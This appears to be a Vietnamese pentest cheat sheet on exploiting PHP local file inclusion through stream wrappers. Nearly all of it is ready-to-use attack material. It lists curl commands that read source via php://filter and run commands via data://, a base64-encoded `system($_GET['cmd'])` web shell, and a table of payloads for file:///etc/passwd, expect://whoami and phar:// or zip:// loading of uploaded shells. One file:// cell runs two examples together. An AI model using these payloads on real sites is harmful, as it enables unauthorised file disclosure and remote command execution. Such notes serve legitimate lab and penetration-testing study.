đọc mã nguồn xem nó hoạt động như nào trước, có thể ko có .php  như admin hoặc admin.php
- [ ] `curl http://<TARGET-IP>:<PORT>/meteor/index.php?page=php://filter/convert.base64-encode/resource=admin.php`
- [ ] `curl "http://<TARGET-IP>:<PORT>/index.php?page=data://text/plain,<?php echo system('ls');?>"`
- [ ] `echo -n '<?php echo system($_GET["cmd"]);?>' | base64`
- [ ] `curl "http://<TARGET-IP>:<PORT>/index.php?page=data://text/plain;base64,PD9waHAgZWNobyBzeXN0ZW0oJF9HRVRbImNtZCJdKTs/Pg==&cmd=ls"`

| Wrapper        | Mục đích                     | Điều kiện khai thác                            | Ví dụ cú pháp thực chiến                                          |
| -------------- | ---------------------------- | ---------------------------------------------- | ----------------------------------------------------------------- |
| `php://filter` | Đọc mã nguồn <br><br>`.php`  | LFI thông thường                               | `?page=php://filter/convert.base64-encode/resource=config.php`    |
| `data://`      | Thực thi lệnh (RCE) nhanh    | allow_url_include<br><br>bật                   | `?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==` |
| `file://`      | Đọc file hệ thống            | Cần đường dẫn tuyệt đối                        | `?page=file:///etc/passwd?page=file://C:/windows/win.ini`         |
| `expect://`    | RCE trực tiếp siêu tốc       | Extension <br><br>expect<br><br>được cài       | `?page=expect://whoami`                                           |
| `phar://`      | Kích hoạt mã độc từ file nén | Up được file (kể cả đuôi <br><br>.jpg<br><br>) | `?page=phar://uploads/avatar.jpg/shell`                           |
| `zip://`       | Kích hoạt mã độc từ file ZIP | Up được file, dùng kí tự <br><br>#             | `?page=zip://uploads/file.png%23payload.php`                      |

